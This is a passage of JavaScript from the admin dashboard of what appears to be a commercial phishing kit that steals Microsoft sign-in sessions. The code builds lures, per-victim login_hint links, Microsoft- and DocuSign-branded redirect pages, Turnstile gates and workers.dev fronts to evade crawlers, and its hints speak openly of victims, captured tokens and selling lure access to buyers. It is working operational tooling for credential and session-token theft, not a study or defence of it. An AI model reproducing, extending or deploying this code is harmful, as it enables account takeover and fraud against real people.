        (r.ok ? '<div class="note mb14">All clear: ' + r.checks.length + ' entry point(s), every crawler leaves our domain.</div>'
              : '<div class="note warn mb14"><b>' + r.problems.length + ' problem(s).</b> Crawlers evaluate our phish on those entry points.</div>') +
        '<div class="card pad0"><table><thead><tr><th>entry point</th><th>kind</th><th></th><th>crawler</th><th>detail</th></tr></thead><tbody>' + rows + '</tbody></table></div>');
    });
  },
  'mg-redir-new': function (slug) { mgNewRedirect(slug); },
  'mg-redir-edit': function (id) { mgRedirEdit(Number(id)); },
  'mg-redir-front': function (id) {
    run(async function () {
      var r = await API.post('/api/profiles/' + mgPid() + '/front/deploy');
      var failed = (r && r.links_failed) || 0;
      toast(failed ? 'deployed, ' + failed + ' failed' : 'front worker deployed', failed ? 'err' : 'ok');
      closeModal();
      mgRedirEdit(Number(id));
    });
  },
  'mg-redir-upload': function (id) {
    var inp = document.getElementById('mgRFileUp');
    if (!inp || !inp.files || !inp.files.length) { toast('choose a file first', 'err'); return; }
    var f = inp.files[0];
    run(async function () {
      await API.postRaw(ep('redirects/' + id + '/upload?name=' + encodeURIComponent(f.name)), f);
      toast('uploaded', 'ok');
      closeModal();
      mgRedirEdit(Number(id));
    });
  },
  'mg-redir-save': function () {
    run(async function () {
      var body = mgRedirCollect();
      var tpl = body.template; delete body.template;
      body.template = tpl;
      await API.post(ep('redirects'), body);
      toast('created', 'ok'); closeModal(); mgRefresh();
    });
  },
  'mg-redir-update': function (id) {
    run(async function () {
      var body = mgRedirCollect();
      delete body.subdomain;
      delete body.template;
      await API.post(ep('redirects/' + id + '/edit'), body);
      toast('saved', 'ok'); closeModal(); mgRefresh();
    });
  },
  'mg-redir-del': function (id) { if (confirm('Delete redirect #' + id + '?')) run(async function () { await API.del(ep('redirects/' + id)); mgRefresh(); }); },
  'mg-redir-preview': function (id, el) { var host = el.getAttribute('data-id'); window.open('https://' + host + '/', '_blank'); },

  'mg-bl-del': function (id) { run(async function () { await API.del(ep('blacklist/' + enc(id))); mgRefresh(); }); },
  'mg-bl-add': function () { },

  'mg-cfg-save': function () {
    run(async function () {
      var ins = $$('[data-mcfg]');
      for (var i = 0; i < ins.length; i++) {
        var k = ins[i].getAttribute('data-mcfg'), v = ins[i].value;
        if ((k === 'teletoken' || k === 'dashboard_pass') && v === '') continue;
        try { await mgSet(k, v); } catch (e) { toast(k + ': ' + e.message, 'err'); }
      }
      var sws = $$('[data-mcfgsw]');
      for (var j = 0; j < sws.length; j++) { try { await mgSet(sws[j].getAttribute('data-mcfgsw'), sws[j].checked ? 'on' : 'off'); } catch (e) {} }
      toast('settings saved', 'ok'); mgRefresh();
    });
  },
  'mg-du-add': function () {
    var box = document.getElementById('mgDUList');
    if (!box) return;
    var d = document.createElement('div');
    d.innerHTML = mgDURow({});
    box.appendChild(d.firstChild);
  },
  'mg-du-rm': function (id, el) {
    var row = el && el.closest ? el.closest('.mgDUrow') : null;
    if (row) row.remove();
  },
  'mg-du-save': function () {
    run(async function () {
      var users = $$('#mgDUList .mgDUrow').map(function (row) {
        var pls = [];
        var cbs = row.querySelectorAll('.mgDUPl');
        for (var i = 0; i < cbs.length; i++) { if (cbs[i].checked) pls.push(cbs[i].value); }
        return {
          username: (row.querySelector('.mgDUuser') || {}).value ? row.querySelector('.mgDUuser').value.trim() : '',
          password: (row.querySelector('.mgDUpass') || {}).value || '',
          phishlets: pls
        };
      }).filter(function (u) { return u.username; });
      await API.post(ep('config/dashboard_users'), { users: users });
      toast('dashboard users saved', 'ok');
      mgRefresh();
    });
  },
  'mg-tg-test': function () { run(async function () { await API.post(ep('integrations/telegram/test')); toast('test sent', 'ok'); }); },
  'mg-gp-test': function () { run(async function () { await API.post(ep('integrations/gophish/test')); toast('GoPhish OK', 'ok'); }); },
  'mg-cert-test': function () { run(async function () { await API.post(ep('cert/test')); toast('cert request sent', 'info'); }); },
  'mg-ts-save': function () { run(async function () { var d = await API.post('/api/profiles/' + mgPid() + '/turnstile', { site_key: $('#mgTsKey').value.trim(), secret_key: $('#mgTsSec').value.trim() }); toast('turnstile saved' + (d.hosts_added && d.hosts_added.length ? ' - widget domains updated' : ''), 'ok'); if (d.warning) toast(d.warning, 'err'); }); },
  'mg-ts-off': function () { run(async function () { await API.post('/api/profiles/' + mgPid() + '/turnstile', { site_key: '', secret_key: '' }); toast('turnstile off', 'ok'); }); }
});

function enc(s) { return encodeURIComponent(s); }
function mgValId(id) { var e = document.getElementById(id); return e ? e.value.trim() : ''; }

function mgBitmRow(r) {
  r = r || {};
  return '<div class="mgBArow row mb8">' +
    '<div class="field"><label>Text regex</label><input class="mgBAtext" value="' + esc(r.text || '') + '" placeholder="Continue with Google"></div>' +
    '<div class="field"><label>URL regex</label><input class="mgBAurl" value="' + esc(r.url || '') + '"></div>' +
    '<div class="field"><label>Click regex</label><input class="mgBAclick" value="' + esc(r.click || '') + '" placeholder="Continue"></div>' +
    '<div class="field" style="max-width:110px"><label>Delay ms</label><input class="mgBAdelay" type="number" value="' + esc(r.delay || 600) + '"></div>' +
    '<button class="btn xs sm danger" data-act="mg-bitm-rmrule" title="Remove rule">✕</button>' +
  '</div>';
}

function mgNewLure(auto, sub) {
  run(async function () {
    var d = await API.get(ep('phishlets'));
    var opts = d.phishlets.map(function (p) { return '<option value="' + esc(p.name) + '">' + esc(p.name) + '</option>'; }).join('');
    openModal(auto ? 'New autolure' : 'New lure',
      '<div class="field"><label>Phishlet</label><select id="mgLPl">' + opts + '</select></div>' +
      '<div class="field"><label>Subdomain</label><input id="mgLSub" placeholder="login"><span class="hint">empty = phishlet landing host</span></div>' +
      (auto ? '<div class="field"><label>Rotation interval</label><input id="mgLInt" placeholder="random 45-90m"><span class="hint">e.g. 30m, 1h</span></div>' : '') +
      '<div class="actions"><button class="btn primary" data-act="mg-lure-create" data-id="' + (auto ? 'auto' : 'lure') + '">Create</button></div>');
  });
}
function mgEditLure(l) {
  function f(label, field, val, hint) { return '<div class="field"><label>' + label + '</label><input data-mlf="' + field + '" value="' + esc(val || '') + '">' + (hint ? '<span class="hint">' + hint + '</span>' : '') + '</div>'; }
  function s(label, field, val, opts, hint) {
    var o = opts.map(function (x) { return '<option value="' + x[0] + '"' + ((val || '') === x[0] ? ' selected' : '') + '>' + esc(x[1]) + '</option>'; }).join('');
    return '<div class="field"><label>' + label + '</label><select data-mlf="' + field + '">' + o + '</select>' + (hint ? '<span class="hint">' + hint + '</span>' : '') + '</div>';
  }
  openModal('Edit lure #' + l.id,
    f('Path', 'path', l.path) + f('Hostname', 'hostname', l.hostname, 'must end with the base domain') +
    f('redirect_url', 'redirect_url', l.redirect_url) + f('UA filter (regex)', 'ua_filter', l.ua_filter) +
    s('login_prompt', 'login_prompt', l.login_prompt,
      [['', 'inherit global'], ['login', 'login - always ask'], ['select_account', 'select_account - account picker'], ['off', 'off - never prompt']],
      'empty = use the global setting; returning-visitor lures want select_account') +
    f('Dashboard user (Basic Auth)', 'view_user', l.view_user, 'set both user + password to let a buyer open the dashboard with these credentials and see only this lure (no query key)') +
    f('Dashboard password (Basic Auth)', 'view_pass', l.view_pass, '') +
    (function () {
      var link = l.link || '';
      var tpl = link + (link.indexOf('?') >= 0 ? '&' : '?') + 'login_hint={email}';
      return '<div class="field"><label>Per-victim link (login_hint)</label>' +
        '<span class="mono copy" data-act="copy" data-copy="' + esc(tpl) + '">' + esc(tpl) + ' &#10697;</span>' +
        '<span class="hint">Replace {email} with the victim address. Microsoft names the account, so it jumps to the password step with the address pre-filled - even on a browser that has never seen this domain (no account picker needed).</span></div>';
    })() +
    f('info', 'info', l.info) + f('active_hours', 'active_hours', l.active_hours, 'HH:MM-HH:MM') +
    f('active_days', 'active_days', l.active_days, 'Mon,Tue,…') + f('active_tz', 'active_tz', l.active_tz, 'IANA tz') +
    f('og_title', 'og_title', l.og_title) + f('og_desc', 'og_desc', l.og_desc) +
    '<div class="actions"><button class="btn primary" data-act="mg-lure-save" data-id="' + l.id + '">Save</button></div>');
}
function mgRedirTemplateURL(slug, o) {
  var msgs = o.messages;
  if (Object.prototype.toString.call(msgs) === '[object Array]') msgs = msgs.join('\n');
  var q = '?target=' + encodeURIComponent(o.target_url || o.target || '') +
    '&delay=' + encodeURIComponent(o.delay || '3') +
    '&brand=' + encodeURIComponent(o.brand || '') +
    '&title=' + encodeURIComponent(o.title || '') +
    '&subtitle=' + encodeURIComponent(o.subtitle || '') +
    '&accent=' + encodeURIComponent(o.accent || '') +
    '&logo=' + encodeURIComponent(o.logo || '') +
    '&button=' + encodeURIComponent(o.button || '') +
    '&file_name=' + encodeURIComponent(o.file_name || '') +
    '&file_size=' + encodeURIComponent(o.file_size || '') +
    '&shared_by=' + encodeURIComponent(o.shared_by || '') +
    '&download_url=' + encodeURIComponent(o.download_url || '') +
    '&messages=' + encodeURIComponent((msgs || '').split('\n').join('|')) +
    '&preview=1';
  if (o.turnstile) {
    q += '&turnstile=1&turnstile_pos=' + encodeURIComponent(o.turnstile_pos || 'slot') +
      '&turnstile_type=' + encodeURIComponent(o.turnstile_type || 'managed') +
      '&turnstile_theme=' + encodeURIComponent(o.turnstile_theme || 'auto');
  }
  return ep('redirect-templates/' + encodeURIComponent(slug) + q);
}

function mgRedirFields(o, isEdit) {
  var logos = ['mark', 'microsoft', 'docusign', 'cloud', 'file', 'ring', 'none'];
  function f(id, label, val, hint, type) {
    return '<div class="field"><label>' + label + '</label><input id="' + id + '" data-mgr="' + id + '" type="' + (type || 'text') + '" value="' + esc(val || '') + '">' + (hint ? '<span class="hint">' + hint + '</span>' : '') + '</div>';
  }
  return '' +
    '<div class="row"><div class="field" style="flex:1"><label>Subdomain</label><input id="mgRSub" value="' + esc(o.subdomain || '') + '"' + (isEdit ? ' disabled' : '') + '><span class="hint">https://&lt;sub&gt;.domain - leave empty to use the bare domain (apex), which stops it being a login entry point</span></div>' +
    '<div class="field" style="flex:2"><label>Target URL</label><input id="mgRUrl" data-mgr="mgRUrl" value="' + esc(o.target_url || '') + '" placeholder="https://login.microsoftonline.com/"></div></div>' +
    '<div class="row"><div class="field"><label>Template</label><select id="mgRTpl">' + (o.templateOptions || '') + '</select></div>' +
    '<div class="field" style="max-width:120px"><label>Delay (s)</label><input id="mgRDelay" data-mgr="mgRDelay" type="number" min="1" max="30" value="' + esc(o.delay || 3) + '"></div>' +
    '<div class="field" style="max-width:150px"><label>Turnstile</label><label class="switch" style="margin-top:6px"><input type="checkbox" id="mgRTs" data-mgr="mgRTs"' + (o.turnstile ? ' checked' : '') + '><span class="track"></span><span class="muted">gate</span></label></div></div>' +
    '<details class="mb14"><summary class="muted" style="cursor:pointer;font-size:12.5px">Turnstile placement</summary>' +
      '<div class="row mt8"><div class="field"><label>Position</label><select id="mgRPos" data-mgr="mgRPos">' +
        ['slot', 'inline', 'overlay', 'center', 'bottom', 'corner'].map(function (x) { return '<option' + (o.turnstile_pos === x ? ' selected' : '') + '>' + x + '</option>'; }).join('') + '</select></div>' +
      '<div class="field"><label>Type</label><select id="mgRType" data-mgr="mgRType">' +
        ['managed', 'non-interactive', 'invisible'].map(function (x) { return '<option' + (o.turnstile_type === x ? ' selected' : '') + '>' + x + '</option>'; }).join('') + '</select></div>' +
      '<div class="field"><label>Theme</label><select id="mgRTheme" data-mgr="mgRTheme">' +
        ['auto', 'light', 'dark'].map(function (x) { return '<option' + (o.turnstile_theme === x ? ' selected' : '') + '>' + x + '</option>'; }).join('') + '</select></div></div>' +
    '</details>' +
    '<div class="row"><div class="field"><label>Brand / wordmark</label><input id="mgRBrand" data-mgr="mgRBrand" value="' + esc(o.brand || '') + '"></div>' +
    '<div class="field" style="max-width:150px"><label>Accent</label><input id="mgRAccent" data-mgr="mgRAccent" value="' + esc(o.accent || '') + '" placeholder="#0067b8"></div>' +
    '<div class="field" style="max-width:170px"><label>Logo</label><input id="mgRLogo" data-mgr="mgRLogo" list="mgLogoList" value="' + esc(o.logo || '') + '" placeholder="or an image URL"><datalist id="mgLogoList">' + logos.map(function (l) { return '<option value="' + l + '">'; }).join('') + '</datalist></div></div>' +
    f('mgRTitle', 'Title', o.title, '') +
    f('mgRSubtitle', 'Subtitle', o.subtitle, '') +
    f('mgRButton', 'Button label', o.button, 'used by templates with a button') +
    '<div class="row"><div class="field" style="flex:2"><label>File name</label><input id="mgRFile" data-mgr="mgRFile" value="' + esc(o.file_name || '') + '" placeholder="Document.pdf"></div>' +
    '<div class="field"><label>File size</label><input id="mgRSize" data-mgr="mgRSize" value="' + esc(o.file_size || '') + '" placeholder="PDF, 2.4 MB"></div></div>' +
    f('mgRBy', 'Shared by', o.shared_by, 'shown in the top bar of the share templates') +
    f('mgRDownload', 'File download link', o.download_url, 'set the target URL to the lure and put the PDF link here: it downloads once the victim has signed in and the tokens are captured') +
    (isEdit ? '<div class="field"><label>Or upload the file</label><div class="row"><input type="file" id="mgRFileUp" style="flex:1"><button class="btn sm" data-act="mg-redir-upload" data-id="' + esc(o.id) + '">Upload</button></div><span class="hint">stored on the server and served as an attachment; replaces the link above' + (o.download_url === '/__file' && o.download_name ? ' (current: ' + esc(o.download_name) + ')' : '') + '</span></div>' : '') +
    '<div class="row"><div class="field" style="max-width:210px"><label>Cloudflare front</label><select id="mgRFront" data-mgr="mgRFront">' + [['', 'inherit global'], ['on', 'on - publish a workers.dev link'], ['off', 'off - plain subdomain only']].map(function (x) { return '<option value="' + x[0] + '"' + ((o.front || '') === x[0] ? ' selected' : '') + '>' + esc(x[1]) + '</option>'; }).join('') + '</select><span class="hint">the emailed link domain, the lure never changes</span></div>' + '<div class="field" style="max-width:230px"><label>workers.dev label</label><input id="mgRFrontName" data-mgr="mgRFrontName" value="' + esc(o.front_worker || '') + '" placeholder="' + esc(o.subdomain || 'page') + '"><span class="hint">link becomes &lt;label&gt;.&lt;account&gt;.workers.dev, empty = the page subdomain</span></div>' + (o.front_url ? '<div class="field" style="flex:2"><label>Front link</label><input value="' + esc(o.front_url) + '" readonly><span class="hint">' + (o.front_on ? 'use Deploy below to build the link' : 'currently off') + '</span></div>' : '') + '</div>' +
    (isEdit ? '<div class="actions mb14"><button class="btn sm" data-act="mg-redir-front" data-id="' + esc(o.id) + '">Deploy front worker</button><span class="hint" style="margin-left:8px">builds this page\'s workers.dev link from here, no need to leave the editor</span></div>' : '') +
    '<div class="field"><label>Status lines (one per line)</label><textarea id="mgRMsgs" data-mgr="mgRMsgs" rows="3">' + esc((o.messages || []).join('\n')) + '</textarea></div>' +
    '<div class="field"><label>Preview</label><iframe id="mgPrev" style="width:100%;height:240px;border:1px solid var(--border);border-radius:10px;background:#fff" src="' + (o.previewURL || '') + '"></iframe></div>' +
    '<div class="actions"><button class="btn primary" data-act="' + (isEdit ? 'mg-redir-update' : 'mg-redir-save') + '" data-id="' + (o.id || '') + '">' + (isEdit ? 'Save changes' : 'Create') + '</button></div>';
}

function mgRedirCollect() {
  function v(id) { var e = document.getElementById(id); return e ? e.value.trim() : ''; }
  function c(id) { var e = document.getElementById(id); return e && e.checked; }
  return {
    subdomain: v('mgRSub'), target_url: v('mgRUrl'), delay: parseInt(v('mgRDelay') || '3', 10), front: v('mgRFront'), front_worker: v('mgRFrontName'),
    template: (document.getElementById('mgRTpl') || {}).value || '',
    turnstile: c('mgRTs'), turnstile_pos: v('mgRPos') || 'slot', turnstile_type: v('mgRType') || 'managed', turnstile_theme: v('mgRTheme') || 'auto',
    brand: v('mgRBrand'), title: v('mgRTitle'), subtitle: v('mgRSubtitle'), accent: v('mgRAccent'),
    logo: v('mgRLogo'), button: v('mgRButton'),
    file_name: v('mgRFile'), file_size: v('mgRSize'), shared_by: v('mgRBy'), download_url: v('mgRDownload'),
    messages: v('mgRMsgs') ? v('mgRMsgs').split('\n') : []
  };
}

var mgPrevT = null;
function mgRedirPreview() {
  clearTimeout(mgPrevT);
  mgPrevT = setTimeout(function () {
    var o = mgRedirCollect();
    var f = document.getElementById('mgPrev');
    if (f) f.src = mgRedirTemplateURL(o.template || 'clean-redirect', o);
  }, 350);
}

function mgNewRedirect(slug) {
  run(async function () {
    var d = await API.get(ep('redirect-templates'));
    if (!d.templates.length) { toast('no templates', 'err'); return; }
    var sel = slug || d.templates[0].slug;
    var opts = d.templates.map(function (t) { return '<option value="' + esc(t.slug) + '"' + (t.slug === sel ? ' selected' : '') + '>' + esc(t.title) + ' (' + esc(t.category) + ')</option>'; }).join('');
    var meta = d.templates.filter(function (t) { return t.slug === sel; })[0] || {};
    var o = {
      template: sel, templateOptions: opts, delay: meta.delay || 3,
      accent: meta.accent || '', logo: meta.logo || '', brand: meta.brand || '',
      title: meta.title_text || '', subtitle: meta.subtitle || '', button: meta.button || '',
      messages: meta.messages || [], turnstile_pos: 'slot', turnstile_type: 'managed', turnstile_theme: 'auto',
      previewURL: mgRedirTemplateURL(sel, { delay: meta.delay || 3, accent: meta.accent, logo: meta.logo, brand: meta.brand, title: meta.title_text, subtitle: meta.subtitle, button: meta.button, messages: (meta.messages || []).join('\n') })
    };
    openModal('New redirect', mgRedirFields(o, false));
    var s = document.getElementById('mgRTpl');
    if (s) s.onchange = mgRedirPreview;
    $$('[data-mgr]').forEach(function (el) { el.addEventListener('input', mgRedirPreview); el.addEventListener('change', mgRedirPreview); });
  });
}

function mgRedirEdit(id) {
  run(async function () {
    var list = await API.get(ep('redirects'));
    var r = list.redirects.filter(function (x) { return x.id === id; })[0];
    if (!r) { toast('not found', 'err'); return; }
    var d = await API.get(ep('redirect-templates'));
    var opts = d.templates.map(function (t) { return '<option value="' + esc(t.slug) + '"' + (t.slug === r.template ? ' selected' : '') + '>' + esc(t.title) + '</option>'; }).join('');
    r.templateOptions = opts;
    r.previewURL = mgRedirTemplateURL(r.template || 'clean-redirect', r);
    openModal('Edit redirect · ' + esc(r.host), mgRedirFields(r, true));
    $$('[data-mgr]').forEach(function (el) { el.addEventListener('input', mgRedirPreview); el.addEventListener('change', mgRedirPreview); });
  });
}

/* blacklist add form */
document.addEventListener('submit', function (e) {
  var f = e.target.closest && e.target.closest('form[data-form="mgbl"]');
  if (!f) return;
  e.preventDefault();
  var ip = f.querySelector('[name=ip]').value.trim();
  run(async function () { await API.post(ep('blacklist'), { ip: ip }); f.reset(); toast('added', 'ok'); mgRefresh(); });
});
document.addEventListener('change', function (e) {
  var el = e.target;
  if (el && el.id === 'mgBlMode') run(async function () { await API.post(ep('blacklist/mode'), { mode: el.value }); toast('mode updated', 'ok'); });
  if (el && el.id === 'cTheme') { mgCampaignApplyThemePreset(el.value); }
});
`
